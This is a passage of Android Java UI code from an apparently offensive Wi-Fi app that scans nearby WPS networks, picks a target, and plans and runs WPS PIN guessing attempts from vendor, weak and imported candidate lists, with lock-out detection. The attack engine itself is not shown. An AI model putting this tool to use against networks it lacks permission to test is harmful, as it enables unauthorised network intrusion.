        pageWps.addView(wpsVerdictCard, topGap(10));

        /* ================= C. 目标卡 =================
         *
         * 只放「当前目标」+ 两个动作（选择 / 扫描）。
         * 26 个 AP 的完整列表不再铺在页面上 —— 它属于「选择」这个动作，
         * 放进弹窗，选完就收起来。 */
        LinearLayout targetCard = AmberTheme.card(this, dp, R);

        LinearLayout tgtHead = new LinearLayout(this);
        tgtHead.setOrientation(LinearLayout.HORIZONTAL);
        tgtHead.setGravity(Gravity.CENTER_VERTICAL);
        TextView tgtLabel = new TextView(this);
        tgtLabel.setText(L.s("目标", "TARGET"));
        tgtLabel.setTextSize(AmberTheme.FS_MICRO);
        tgtLabel.setTextColor(AmberTheme.TEXT_FAINT);
        tgtLabel.setLetterSpacing(0.12f);
        tgtHead.addView(tgtLabel, new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));

        wpsPickBtn = AmberTheme.action(this, dp, L.s("选择", "Pick"),
                AmberTheme.BTN_SECONDARY);
        wpsPickBtn.setTextSize(FS_TINY);
        wpsPickBtn.setSingleLine(true);
        wpsPickBtn.setPadding(px(14), px(5), px(14), px(5));
        wpsPickBtn.setOnClickListener(v -> openWpsPicker());
        tgtHead.addView(wpsPickBtn);

        Button scanBtn = AmberTheme.action(this, dp, L.s("扫描", "Scan"),
                AmberTheme.BTN_SECONDARY);
        scanBtn.setTextSize(FS_TINY);
        scanBtn.setSingleLine(true);
        scanBtn.setPadding(px(14), px(5), px(14), px(5));
        scanBtn.setOnClickListener(v -> doWpsScan());
        LinearLayout.LayoutParams scanLp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        scanLp.leftMargin = px(6);
        tgtHead.addView(scanBtn, scanLp);
        targetCard.addView(tgtHead);

        LinearLayout curRow = new LinearLayout(this);
        curRow.setOrientation(LinearLayout.HORIZONTAL);
        curRow.setGravity(Gravity.CENTER_VERTICAL);
        wpsTargetSsidV = new TextView(this);
        wpsTargetSsidV.setTextSize(AmberTheme.FS_TITLE);
        wpsTargetSsidV.setTextColor(TEXT);
        wpsTargetSsidV.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        wpsTargetSsidV.setSingleLine(true);
        wpsTargetSsidV.setEllipsize(TextUtils.TruncateAt.END);
        curRow.addView(wpsTargetSsidV, new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
        wpsCapTag = new TextView(this);
        wpsCapTag.setTextSize(AmberTheme.FS_LABEL);
        wpsCapTag.setPadding(px(10), px(4), px(10), px(4));
        curRow.addView(wpsCapTag);
        targetCard.addView(curRow, topGap(8));

        wpsTargetBssidV = new TextView(this);
        wpsTargetBssidV.setTextSize(AmberTheme.FS_SMALL);
        wpsTargetBssidV.setTextColor(AmberTheme.TEXT_DIM);
        wpsTargetBssidV.setTypeface(Typeface.MONOSPACE);
        wpsTargetBssidV.setSingleLine(true);
        wpsTargetBssidV.setEllipsize(TextUtils.TruncateAt.END);
        targetCard.addView(wpsTargetBssidV, topGap(4));

        wpsPickedMeta = new TextView(this);
        wpsPickedMeta.setTextSize(AmberTheme.FS_MICRO);
        wpsPickedMeta.setTextColor(AmberTheme.TEXT_DIM);
        wpsPickedMeta.setText(L.s("信号 -- dBm · 最近扫描：--",
                "rssi -- dBm · last scan: --"));
        targetCard.addView(wpsPickedMeta, topGap(2));

        wpsScanStatus = new TextView(this);
        wpsScanStatus.setTextSize(AmberTheme.FS_SMALL);
        wpsScanStatus.setTextColor(AmberTheme.TEXT_FAINT);
        wpsScanStatus.setLineSpacing(px(3), 1f);
        targetCard.addView(wpsScanStatus, topGap(8));

        wpsScanBar = new android.widget.ProgressBar(this, null,
                android.R.attr.progressBarStyleHorizontal);
        wpsScanBar.setIndeterminate(true);
        wpsScanBar.setVisibility(View.GONE);
        targetCard.addView(wpsScanBar, topGap(6));

        /* 目标行不再直接挂在页面上（改由「选择」弹窗承载）。
         * 仍然保留这个容器，因为 renderWpsTargets() 的整套行渲染
         * 是经过验证的实现，弹窗里复用同一份，避免两套列表两种行为。 */
        wpsTargetList = new LinearLayout(this);
        wpsTargetList.setOrientation(LinearLayout.VERTICAL);

        pageWps.addView(targetCard, sectionGap());

        /* ================= D. 计划卡 =================
         *
         * 由 WpsPlan 决定「按什么顺序试」，界面只展示。
         * **不再有「策略选择器」**，也**不再有拆半**（本机不成立，已移除）。 */
        LinearLayout planCard = AmberTheme.card(this, dp, R);

        LinearLayout planHead = new LinearLayout(this);
        planHead.setOrientation(LinearLayout.HORIZONTAL);
        planHead.setGravity(Gravity.CENTER_VERTICAL);
        TextView planLabel = new TextView(this);
        planLabel.setText(L.s("将尝试", "PLAN"));
        planLabel.setTextSize(AmberTheme.FS_MICRO);
        planLabel.setTextColor(AmberTheme.TEXT_FAINT);
        planLabel.setLetterSpacing(0.12f);
        planHead.addView(planLabel, new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
        wpsPlanTotal = new TextView(this);
        wpsPlanTotal.setTextSize(AmberTheme.FS_MICRO);
        wpsPlanTotal.setTextColor(AmberTheme.TEXT_DIM);
        wpsPlanTotal.setTypeface(Typeface.MONOSPACE);
        planHead.addView(wpsPlanTotal);
        planCard.addView(planHead);

        wpsPlanList = new LinearLayout(this);
        wpsPlanList.setOrientation(LinearLayout.VERTICAL);
        planCard.addView(wpsPlanList, topGap(4));

        wpsPlanHeadline = new TextView(this);
        wpsPlanHeadline.setTextSize(AmberTheme.FS_MICRO);
        wpsPlanHeadline.setTextColor(AmberTheme.TEXT_FAINT);
        wpsPlanHeadline.setLineSpacing(px(3), 1f);
        planCard.addView(wpsPlanHeadline, topGap(6));

        wpsImportRow = new LinearLayout(this);
        wpsImportRow.setOrientation(LinearLayout.HORIZONTAL);
        Button pasteBtn = btnSecondary(L.s("粘贴导入", "Paste"));
        pasteBtn.setTextSize(FS_TINY);
        pasteBtn.setOnClickListener(v -> showWpsPasteDialog());
        wpsImportRow.addView(pasteBtn, gapWeight(8));
        Button fileBtn = btnSecondary(L.s("从文件", "From file"));
        fileBtn.setTextSize(FS_TINY);
        fileBtn.setOnClickListener(v -> pickWpsFile());
        wpsImportRow.addView(fileBtn, gapWeight(8));
        Button clearBtn = btnSecondary(L.s("清空", "Clear"));
        clearBtn.setTextSize(FS_TINY);
        clearBtn.setOnClickListener(v -> {
            io.github.wlmosv_png.wpaforge.wps.WpsDataManager.clear(getFilesDir());
            refreshWpsImportLine();
            renderWpsPlanCard();
            Toast.makeText(this, L.s("已清空我的列表", "List cleared"),
                    Toast.LENGTH_SHORT).show();
        });
        wpsImportRow.addView(clearBtn, gapWeight(0));
        planCard.addView(wpsImportRow, topGap(10));

        wpsImportLine = new TextView(this);
        wpsImportLine.setTextSize(AmberTheme.FS_MICRO);
        wpsImportLine.setTextColor(AmberTheme.TEXT_FAINT);
        planCard.addView(wpsImportLine, topGap(4));

        pageWps.addView(planCard, sectionGap());

        /* ================= E. 事实卡（三行） =================
         * ① 目标宣告 ② 本机通道 ③ 实际尝试 —— 这是「凭什么这么说」的依据。
         * 长解释留在「?」帮助里，屏上只留谁 + 现在什么状态。 */
        wpsSummaryCard = AmberTheme.card(this, dp, R);
        TextView sumLabel = new TextView(this);
        sumLabel.setText(L.s("依据", "EVIDENCE"));
        sumLabel.setTextSize(AmberTheme.FS_MICRO);
        sumLabel.setTextColor(AmberTheme.TEXT_FAINT);
        sumLabel.setLetterSpacing(0.12f);
        wpsSummaryCard.addView(sumLabel);
        wpsCapValue = summaryRow(wpsSummaryCard, L.s("目标宣告", "AP declares"), 8);
        wpsEnvValue = summaryRow(wpsSummaryCard, L.s("本机通道", "Local channel"), 6);
        wpsTryValue = summaryRow(wpsSummaryCard, L.s("实际尝试", "Attempts"), 6);
        wpsProofValue = summaryRow(wpsSummaryCard, L.s("命中验证", "Hit proof"), 6);
        pageWps.addView(wpsSummaryCard, sectionGap());

        /* ================= F. 动作卡 ================= */
        LinearLayout opCard = AmberTheme.card(this, dp, R);
        LinearLayout actRow = new LinearLayout(this);
        actRow.setOrientation(LinearLayout.HORIZONTAL);

        wpsStartBtn = AmberTheme.action(this, dp, L.s("开始尝试", "Start"),
                AmberTheme.BTN_PRIMARY);
        wpsStartBtn.setOnClickListener(v -> startWps());
        actRow.addView(wpsStartBtn, gapWeight(10));

        wpsStopBtn = AmberTheme.action(this, dp, L.s("停止", "Stop"),
                AmberTheme.BTN_NEUTRAL);
        wpsStopBtn.setOnClickListener(v -> stopWps());
        actRow.addView(wpsStopBtn, gapWeight(0));
        opCard.addView(actRow);

        /* 引擎状态压成一行：接管是必需的（系统 supplicant 被裁剪），
         * 所以不把它做成需要用户理解的开关，只在必要时出现「恢复网络」。 */
        wpsEngineLine = new TextView(this);
        wpsEngineLine.setTextSize(AmberTheme.FS_MICRO);
        wpsEngineLine.setTextColor(AmberTheme.TEXT_FAINT);
        wpsEngineLine.setLineSpacing(px(3), 1f);
        opCard.addView(wpsEngineLine, topGap(8));

        wpsTakeoverRestoreBtn = btnSecondary(L.s("恢复网络（异常兜底）", "Restore network"));
        wpsTakeoverRestoreBtn.setTextSize(FS_TINY);
        wpsTakeoverRestoreBtn.setOnClickListener(v -> onForceRestoreNetwork());
        wpsTakeoverRestoreBtn.setVisibility(View.GONE);
        opCard.addView(wpsTakeoverRestoreBtn, topGap(8));

        LinearLayout subRow = new LinearLayout(this);
        subRow.setOrientation(LinearLayout.HORIZONTAL);
        wpsHistoryBtn = btnSecondary(L.s("记录", "History"));
        wpsHistoryBtn.setTextSize(FS_TINY);
        wpsHistoryBtn.setOnClickListener(v -> showWpsHistoryDialog());
        subRow.addView(wpsHistoryBtn, gapWeight(8));
        wpsEvidenceBtn = btnSecondary(L.s("证据", "Evidence"));
        wpsEvidenceBtn.setTextSize(FS_TINY);
        wpsEvidenceBtn.setOnClickListener(v -> showWpsEvidenceDialog());
        subRow.addView(wpsEvidenceBtn, gapWeight(0));
        opCard.addView(subRow, topGap(8));

        pageWps.addView(opCard, sectionGap());

        /* ================= G. 进度卡 ================= */
        LinearLayout progCard = AmberTheme.card(this, dp, R);

        wpsStatusLine = new TextView(this);
        wpsStatusLine.setTextSize(AmberTheme.FS_STATE);
        wpsStatusLine.setTextColor(TEXT);
        wpsStatusLine.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        wpsStatusLine.setLineSpacing(px(3), 1f);
        progCard.addView(wpsStatusLine);

        wpsProgressBar = new android.widget.ProgressBar(this, null,
                android.R.attr.progressBarStyleHorizontal);
        wpsProgressBar.setMax(1000);
        wpsProgressBar.setProgress(0);
        wpsProgressBar.setProgressTintList(
                android.content.res.ColorStateList.valueOf(ACCENT));
        wpsProgressBar.setProgressBackgroundTintList(
                android.content.res.ColorStateList.valueOf(AmberTheme.CARD_3));
        wpsProgressBar.setVisibility(View.GONE);
        progCard.addView(wpsProgressBar, topGap(10));

        wpsProgressLine = new TextView(this);
        wpsProgressLine.setTextSize(FS_TINY);
        wpsProgressLine.setTextColor(AmberTheme.TEXT_DIM);
        wpsProgressLine.setTypeface(Typeface.MONOSPACE);
        wpsProgressLine.setLineSpacing(px(4), 1f);
        progCard.addView(wpsProgressLine, topGap(8));

        pageWps.addView(progCard, sectionGap());

        /* ================= H. 协议卡 =================
         *
         * 系统 supplicant 的 logcat 里 0 条 WPS 日志，所以「走到哪一步」
         * 以前全靠猜。接管模式有完整 -dd 日志，这里把**协议级事实**摆出来：
         * M2D 收到没有、E-Hash1/2 校验结果、EAP 是否失败。
         * 等宽、暗底 —— 像仪表盘，不像一段散文。 */
        LinearLayout protoCard = AmberTheme.card(this, dp, R);

        LinearLayout protoHead = new LinearLayout(this);
        protoHead.setOrientation(LinearLayout.HORIZONTAL);
        protoHead.setGravity(Gravity.CENTER_VERTICAL);
        TextView protoLabel = new TextView(this);
        protoLabel.setText(L.s("协议", "PROTOCOL"));
        protoLabel.setTextSize(AmberTheme.FS_MICRO);
        protoLabel.setTextColor(AmberTheme.TEXT_FAINT);
        protoLabel.setLetterSpacing(0.12f);
        protoHead.addView(protoLabel, new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
        wpsProtoBadge = new TextView(this);
        wpsProtoBadge.setTextSize(AmberTheme.FS_MICRO);
        wpsProtoBadge.setPadding(px(8), px(2), px(8), px(2));
        wpsProtoBadge.setBackground(roundBg(AmberTheme.CARD_3, AmberTheme.RADIUS_CHIP));
        wpsProtoBadge.setTextColor(AmberTheme.TEXT_DIM);
        protoHead.addView(wpsProtoBadge);
        protoCard.addView(protoHead);

        wpsProtoView = new TextView(this);
        wpsProtoView.setTextSize(FS_TINY);
        wpsProtoView.setTypeface(Typeface.MONOSPACE);
        wpsProtoView.setTextColor(AmberTheme.TERM_FG);
        wpsProtoView.setLineSpacing(px(5), 1f);
        wpsProtoView.setPadding(px(12), px(9), px(12), px(9));
        wpsProtoView.setBackground(roundBgStatic(AmberTheme.SUNKEN, AmberTheme.RADIUS_CHIP));
        wpsProtoView.setText(L.s("等待任务…", "waiting…"));
        protoCard.addView(wpsProtoView, topGap(8));

        pageWps.addView(protoCard, sectionGap());

        /* ================= I. 日志（折叠 + 级别筛选） ================= */
        wpsLogHeader = new LinearLayout(this);
        wpsLogHeader.setOrientation(LinearLayout.HORIZONTAL);
        wpsLogHeader.setGravity(Gravity.CENTER_VERTICAL);
        wpsLogHeader.setPadding(px(4), px(8), px(4), px(8));
        wpsLogChevron = new ImageView(this);
        wpsLogChevron.setImageDrawable(new io.github.wlmosv_png.wpaforge.ui.StatusIcons(
                io.github.wlmosv_png.wpaforge.ui.StatusIcons.Kind.CHEVRON_RIGHT, ACCENT));
        wpsLogHeader.addView(wpsLogChevron, new LinearLayout.LayoutParams(
                Math.round(13 * dp), Math.round(26 * dp)));
        TextView logTitle = new TextView(this);
        logTitle.setText(L.s("运行日志", "LOG"));
        logTitle.setTextSize(AmberTheme.FS_SMALL);
        logTitle.setTextColor(TEXT_DIM);
        logTitle.setLetterSpacing(0.04f);
        logTitle.setSingleLine(true);
        LinearLayout.LayoutParams logTitleLp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        logTitleLp.leftMargin = px(6);
        logTitleLp.rightMargin = px(8);
        wpsLogHeader.addView(logTitle, logTitleLp);

        wpsLogCount = new TextView(this);
        wpsLogCount.setTextSize(AmberTheme.FS_SMALL);
        wpsLogCount.setTextColor(AmberTheme.TEXT_FAINT);
        wpsLogCount.setSingleLine(true);
        wpsLogHeader.addView(wpsLogCount);
        View logSpacer = new View(this);
        wpsLogHeader.addView(logSpacer, new LinearLayout.LayoutParams(0, 1, 1f));

        wpsLogChipKey = makeFlowChip(L.s("关键", "Key"), null);
        wpsLogChipKey.setOnClickListener(v -> setWpsLogLevel(
                io.github.wlmosv_png.wpaforge.wps.WpsLogManager.Level.INFO));
        wpsLogHeader.addView(wpsLogChipKey);
        wpsLogChipIssue = makeFlowChip(L.s("问题", "Issues"), null);
        wpsLogChipIssue.setOnClickListener(v -> setWpsLogLevel(
                io.github.wlmosv_png.wpaforge.wps.WpsLogManager.Level.WARN));
        wpsLogHeader.addView(wpsLogChipIssue);
        wpsLogChipAll = makeFlowChip(L.s("全部", "All"), null);
        wpsLogChipAll.setOnClickListener(v -> setWpsLogLevel(
                io.github.wlmosv_png.wpaforge.wps.WpsLogManager.Level.DEBUG));
        wpsLogHeader.addView(wpsLogChipAll);
        wpsLogHeader.setOnClickListener(v -> toggleWpsLog());
        pageWps.addView(wpsLogHeader);

        wpsLogCard = AmberTheme.card(this, dp, R);
        wpsLogCard.setPadding(px(10), px(8), px(10), px(8));
        wpsLogScroll = new android.widget.ScrollView(this);
        wpsLogScroll.setVisibility(View.GONE);
        wpsLogScroll.setOnTouchListener((v, e) -> {
            if (e.getAction() == android.view.MotionEvent.ACTION_DOWN) {
                v.getParent().requestDisallowInterceptTouchEvent(true);
            } else if (e.getAction() == android.view.MotionEvent.ACTION_UP
                    || e.getAction() == android.view.MotionEvent.ACTION_CANCEL) {
                v.getParent().requestDisallowInterceptTouchEvent(false);
            }
            return false;
        });
        wpsLogView = new TextView(this);
        wpsLogView.setTextSize(FS_TINY);
        wpsLogView.setTypeface(Typeface.MONOSPACE);
        wpsLogView.setTextColor(AmberTheme.TERM_FG);
        wpsLogView.setLineSpacing(px(3), 1f);
        wpsLogView.setTextIsSelectable(true);
        wpsLogView.setText(L.s("[*] 就绪\n", "[*] ready\n"));
        wpsLogScroll.addView(wpsLogView);
        wpsLogCard.addView(wpsLogScroll, new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, px(200)));
        wpsLogCard.setVisibility(View.GONE);
        pageWps.addView(wpsLogCard);

        /* ================= 初始化 ================= */
        refreshWpsButtons();
        refreshWpsProgress();
        renderWpsPlanCard();
        renderWpsSummary();
        renderWpsEngineLine();
        styleWpsLogFilter();
        refreshWpsLogView();
        runWpsEnvCheck();
        showWpsNotScanned();
    }

    // ================================================================ 1.9.106 新界面

    /**
     * 当前选中目标的「AP 是否接受外部 PIN」结论（单一来源）。
     *
     * <p>直接复用扫描阶段已经算好的 {@code wpsVerdict}（PIN_OK / NO_PIN /
     * LOCKED / UNKNOWN）—— 那是读 WSC IE 得出的，与
     * {@code WpsHelper.pinCapable} 同一判据。**不重新推导**，避免两套逻辑漂移。
     */
    private io.github.wlmosv_png.wpaforge.wps.WpsPlan.ApPin wpsApPinOf(
            io.github.wlmosv_png.wpaforge.wps.WpsController.Target t) {
        if (t == null) return io.github.wlmosv_png.wpaforge.wps.WpsPlan.ApPin.UNKNOWN;
        String v = t.wpsVerdict == null ? "UNKNOWN" : t.wpsVerdict.trim();
        if ("PIN_OK".equals(v)) return io.github.wlmosv_png.wpaforge.wps.WpsPlan.ApPin.YES;
        if ("NO_PIN".equals(v) || "LOCKED".equals(v)) {
            return io.github.wlmosv_png.wpaforge.wps.WpsPlan.ApPin.NO;
        }
        // UNKNOWN：没读到 WSC IE —— 不等于不支持
        return io.github.wlmosv_png.wpaforge.wps.WpsPlan.ApPin.UNKNOWN;
    }

    /** 目标列表进弹窗时，选完要能自己关掉。 */
    private io.github.wlmosv_png.wpaforge.ui.NetDialog wpsPickerDialog;
    /** 弹窗打开期间 {@link #wpsTargetList} 指向弹窗容器，这是原容器。 */
    private LinearLayout wpsTargetListKeep;

    /**
     * 「选择目标」弹窗。
     *
     * <h3>为什么把列表搬出页面</h3>
     * 26 个 AP 铺在页面上，会把「能不能打」挤到两屏之外 —— 而后者才是用户来这页的原因。
     * 列表属于「选择」这个动作，用弹窗承载：点开、选完、关掉。
     *
     * <p>行渲染**复用** {@link #renderWpsTargets()}（已通过门禁的实现），
     * 不另写一套列表 —— 两套列表必然两种行为。
     */
    private void openWpsPicker() {
        LinearLayout host = new LinearLayout(this);
        host.setOrientation(LinearLayout.VERTICAL);

        android.widget.ScrollView sc = new android.widget.ScrollView(this);
        sc.addView(host, new ViewGroup.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT));

        if (wpsTargetMgr.targets().isEmpty()) {
            TextView empty = new TextView(this);
            empty.setText(L.s("还没有扫描结果 —— 关掉这里，点「扫描」找附近的 WPS 网络。",
                    "Nothing scanned yet - close this and tap Scan for nearby WPS networks."));
            empty.setTextSize(AmberTheme.FS_BODY);
            empty.setTextColor(AmberTheme.TEXT_DIM);
            empty.setPadding(px(4), px(8), px(4), px(8));
            host.addView(empty);
        }
        int worth = 0;
        for (io.github.wlmosv_png.wpaforge.wps.WpsController.Target tg : wpsTargetMgr.targets()) {
            io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.Capability c =
                    wpsCapabilityOf(tg);
            String v = c == null ? io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.V_UNKNOWN
                    : c.verdict;
            if (!io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.V_NO_PIN.equals(v)
                    && !io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.V_LOCKED.equals(v)) {
                worth++;
            }
        }
        io.github.wlmosv_png.wpaforge.ui.NetDialog dlg =
                new io.github.wlmosv_png.wpaforge.ui.NetDialog(this,
                        L.s("选择目标", "Pick a target"),
                        L.s("附近 " + wpsTargetMgr.targets().size() + " 个 WPS 网络 · 其中 "
                                        + worth + " 个值得试（不接受的会标「不建议」）",
                                wpsTargetMgr.targets().size() + " WPS networks nearby · "
                                        + worth + " worth trying"));
        dlg.addView(sc);
        /* 弱信号的 BSSID 常常一轮扫不到，而同一 SSID 下不同 BSSID 的行为可以完全相反
         *（实测 CMCC-6339 的 ...2b 可打、...2c 完全不响应）。手动输入留在这里，
         * 而不是在页面上再摆一个按钮 —— 它是「选择目标」的一个特例，不是并列动作。 */
        dlg.addItem(L.s("手动输入 BSSID…", "Enter a BSSID manually…"), nd -> showAddTargetDialog());
        dlg.setPositive(L.s("完成", "Done"), null);

        wpsTargetListKeep = wpsTargetList;
        wpsTargetList = host;
        wpsPickerDialog = dlg;
        renderWpsTargets();
        dlg.show();
    }

    /** 弹窗里选了目标：收起弹窗并把容器换回页面自己的。 */
    private void closeWpsPicker() {
        if (wpsTargetListKeep != null) {
            wpsTargetList = wpsTargetListKeep;
            wpsTargetListKeep = null;
        }
        if (wpsPickerDialog != null) {
            try {
                wpsPickerDialog.dismiss();
            } catch (Throwable ignored) {
            }
            wpsPickerDialog = null;
        }
    }

    /**
     * 渲染「将尝试」卡（1.9.106）。
     *
     * <p>数据全部来自 {@link io.github.wlmosv_png.wpaforge.wps.WpsPlan#decide}，
     * 界面只负责画。用户不需要理解策略名词，也不需要选。
     * <p>**只有会被执行的步骤**出现在这里（拆半已从产品移除）。
     */
    private void renderWpsPlanCard() {
        if (wpsPlanList == null) return;
        final boolean zh = zhUi();
        wpsPlanList.removeAllViews();

        io.github.wlmosv_png.wpaforge.wps.WpsController.Target t = wpsTargetMgr.selected();
        io.github.wlmosv_png.wpaforge.wps.WpsPlan.Plan plan = wpsCurrentPlan(t);
        wpsPlanCount = plan.runnable ? plan.totalCount : 0;

        if (wpsPlanTotal != null) {
            wpsPlanTotal.setText(plan.runnable && plan.totalCount > 0
                    ? plan.totalCount + L.s(" 次", " tries") : "");
        }

        // 没选目标：不列步骤 —— 否则「先选一个目标」和「将尝试 65 次」自相矛盾
        if (t == null) {
            if (wpsPlanTotal != null) wpsPlanTotal.setText("");
            if (wpsPlanHeadline != null) {
                wpsPlanHeadline.setText(L.s("选好目标后，这里会列出会依次尝试什么、大概要多久。",
                        "Once a target is picked, the steps and the time estimate show up here."));
                wpsPlanHeadline.setTextColor(AmberTheme.TEXT_FAINT);
            }
            if (wpsImportRow != null) wpsImportRow.setVisibility(View.GONE);
            if (wpsImportLine != null) wpsImportLine.setVisibility(View.GONE);
            renderWpsHero(plan, t);
            return;
        }

        // 步骤行：序号 + 名称 + 条数 + 一行理由
        int idx = 0;
        for (io.github.wlmosv_png.wpaforge.wps.WpsPlan.Step st : plan.steps) {
            LinearLayout row = new LinearLayout(this);
            row.setOrientation(LinearLayout.HORIZONTAL);
            row.setGravity(Gravity.CENTER_VERTICAL);
            row.setPadding(px(2), px(6), px(2), px(6));

            TextView num = new TextView(this);
            num.setTextSize(AmberTheme.FS_SMALL);
            num.setTextColor(ACCENT);
            num.setTypeface(Typeface.MONOSPACE);
            num.setText(String.valueOf(++idx));
            num.setPadding(px(4), 0, px(11), 0);
            row.addView(num);

            LinearLayout col = new LinearLayout(this);
            col.setOrientation(LinearLayout.VERTICAL);
            TextView nm = new TextView(this);
            nm.setText(st.label(zh));
            nm.setTextSize(AmberTheme.FS_BODY);
            nm.setTextColor(TEXT);
            nm.setSingleLine(true);
            nm.setEllipsize(TextUtils.TruncateAt.END);
            col.addView(nm);
            TextView why = new TextView(this);
            why.setText(st.why(zh));
            why.setTextSize(AmberTheme.FS_MICRO);
            why.setTextColor(AmberTheme.TEXT_FAINT);
            col.addView(why, topGap(2));
            row.addView(col, new LinearLayout.LayoutParams(
                    0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));

            TextView est = new TextView(this);
            est.setTextSize(AmberTheme.FS_SMALL);
            est.setTextColor(AmberTheme.TEXT_DIM);
            est.setTypeface(Typeface.MONOSPACE);
            est.setText(String.valueOf(st.count));
            row.addView(est);

            wpsPlanList.addView(row);
        }

        /* 小字：时间区间 + 锁定警示。
         * 时间必须给**区间**：单次尝试 8 秒（AP 立刻拒绝）到 30 秒（等满窗口），
         * 报一个确定的分钟数就是撒谎。 */
        if (wpsPlanHeadline != null) {
            if (plan.runnable && plan.totalCount > 0) {
                String a = io.github.wlmosv_png.wpaforge.wps.WpsPlan
                        .humanDuration(plan.fastSeconds(), zh);
                /* 上界用**真正在执行时使用的窗口**算，不用另一个常量 ——
                 * 页面上写 30 秒、执行时等 30 秒必须是同一件事。 */
                final int slowSec = (plan.totalCount * WPS_PER_TRY_SEC);
                String b = io.github.wlmosv_png.wpaforge.wps.WpsPlan
                        .humanDuration(slowSec, zh);
                final boolean readable = "READABLE".equals(io.github.wlmosv_png.wpaforge.wps
                        .WpsController.lastEvReadability());
                wpsPlanHeadline.setText(L.s(
                        "预计 " + a + " ~ " + b + "（单次 8~30 秒 · 窗口 "
                                + WPS_PER_TRY_SEC + " 秒；明显无效的候选会快速跳过）。"
                                + "连续尝试可能触发 AP 锁定，遇到会自动停。"
                                + "\n协议消息：" + (readable ? "可读（命中可被协议验证）"
                                : "未观测到（命中只能到「待验证」）"),
                        "Est. " + a + " ~ " + b + " (8-30 s per try; hopeless candidates are "
                                + "skipped fast). Repeated tries may trigger AP WPS lock-out; "
                                + "the run stops if that happens."));
                wpsPlanHeadline.setTextColor(AmberTheme.TEXT_FAINT);
            } else if (!plan.runnable) {
                wpsPlanHeadline.setText(L.s("没有可执行的步骤 —— 原因见上面的结论。",
                        "Nothing to run - see the verdict above."));
                wpsPlanHeadline.setTextColor(AmberTheme.WARN);
            } else {
                wpsPlanHeadline.setText("");
            }
        }

        // 自定义列表入口：只在有列表或已选目标时显示（否则是噪声）
        if (wpsImportRow != null) {
            wpsImportRow.setVisibility(t != null ? View.VISIBLE : View.GONE);
        }
        if (wpsImportLine != null) {
            wpsImportLine.setVisibility(t != null ? View.VISIBLE : View.GONE);
        }

        renderWpsHero(plan, t);
    }

    /** 计划总条数（结论带显示进度时要用）。 */
    private int wpsPlanCount;

    /**
     * 当前目标的计划 —— **界面显示与执行用的是同一份**。
     *
     * <p>这一点必须单点：曾经「界面说会试 68 条、实际只跑 65 条」这种错位，
     * 根源就是两处各自算一次候选数。
     */
    private io.github.wlmosv_png.wpaforge.wps.WpsPlan.Plan wpsCurrentPlan(
            io.github.wlmosv_png.wpaforge.wps.WpsController.Target t) {
        int vendor = 0, custom = 0, weak = 0;
        try {
            if (t != null) {
                vendor = io.github.wlmosv_png.wpaforge.wps.WpsStrategyManager
                        .candidates(0, t.bssid, getFilesDir()).size();
                custom = io.github.wlmosv_png.wpaforge.wps.WpsStrategyManager
                        .candidates(2, t.bssid, getFilesDir()).size();
            }
            weak = io.github.wlmosv_png.wpaforge.wps.WpsStrategyManager
                    .candidates(1, "", getFilesDir()).size();
        } catch (Throwable ignored) {
        }
        return io.github.wlmosv_png.wpaforge.wps.WpsPlan.decide(
                wpsApPinOf(t), vendor, custom, weak);
    }

    /**
     * 渲染结论带（全页最重要的一块）。
     *
     * <p>优先级：运行中 &gt; 没选目标 &gt; 打不了 &gt; 可打。
     * 只回答一个问题：**现在能不能按「开始」，按了会发生什么**。
     */
    private void renderWpsHero(io.github.wlmosv_png.wpaforge.wps.WpsPlan.Plan plan,
                               io.github.wlmosv_png.wpaforge.wps.WpsController.Target t) {
        if (wpsVerdictLine == null) return;
        final boolean zh = zhUi();
        final boolean running = wpsTaskMgr().isActive();
        String head;
        String why;
        int bg;
        int edge;

        if (running) {
            int done = wpsSession == null ? 0 : wpsSession.tried;
            int total = Math.max(wpsPlanCount, done);
            head = L.s("正在尝试 " + done + " / " + total,
                    "running " + done + " / " + total);
            long el = wpsSession == null ? 0 : wpsSession.totalMs;
            String eta = L.s("已用 ", "elapsed ") + io.github.wlmosv_png.wpaforge.wps
                    .WpsEngine.human(el);
            if (wpsPlanCount > done && done > 0 && el > 0) {
                long per = el / done;
                eta += L.s(" · 剩余约 ", " · eta ")
                        + io.github.wlmosv_png.wpaforge.wps.WpsEngine
                        .human(per * (wpsPlanCount - done));
            }
            why = eta;
            bg = AmberTheme.ACCENT_BG;
            edge = AmberTheme.ACCENT_EDGE;
        } else if (wpsSession != null
                && !io.github.wlmosv_png.wpaforge.wps.WpsEngine.V_RUNNING
                        .equals(wpsSession.verdict)) {
            /* 已经跑过一轮并且有终局判定：结论带必须给**结论**，
             * 而不是继续挂着开跑前的「可以打 · 65 次」——
             * 那会让人以为任务还在等开始（自测时就是这样误读的）。 */
            head = io.github.wlmosv_png.wpaforge.wps.WpsEngine.verdictText(
                    wpsSession.verdict, zh);
            why = L.s("按「重新开始」可以再试一次；换目标也可以。",
                    "Press Restart to try again, or pick another target.");
            boolean hit = io.github.wlmosv_png.wpaforge.wps.WpsEngine.V_HIT
                    .equals(wpsSession.verdict);
            boolean dead = io.github.wlmosv_png.wpaforge.wps.WpsEngine.V_NO_PIN
                    .equals(wpsSession.verdict)
                    || io.github.wlmosv_png.wpaforge.wps.WpsEngine.V_LOCKED
                    .equals(wpsSession.verdict)
                    || io.github.wlmosv_png.wpaforge.wps.WpsEngine.V_AP_LOCKED
                    .equals(wpsSession.verdict);
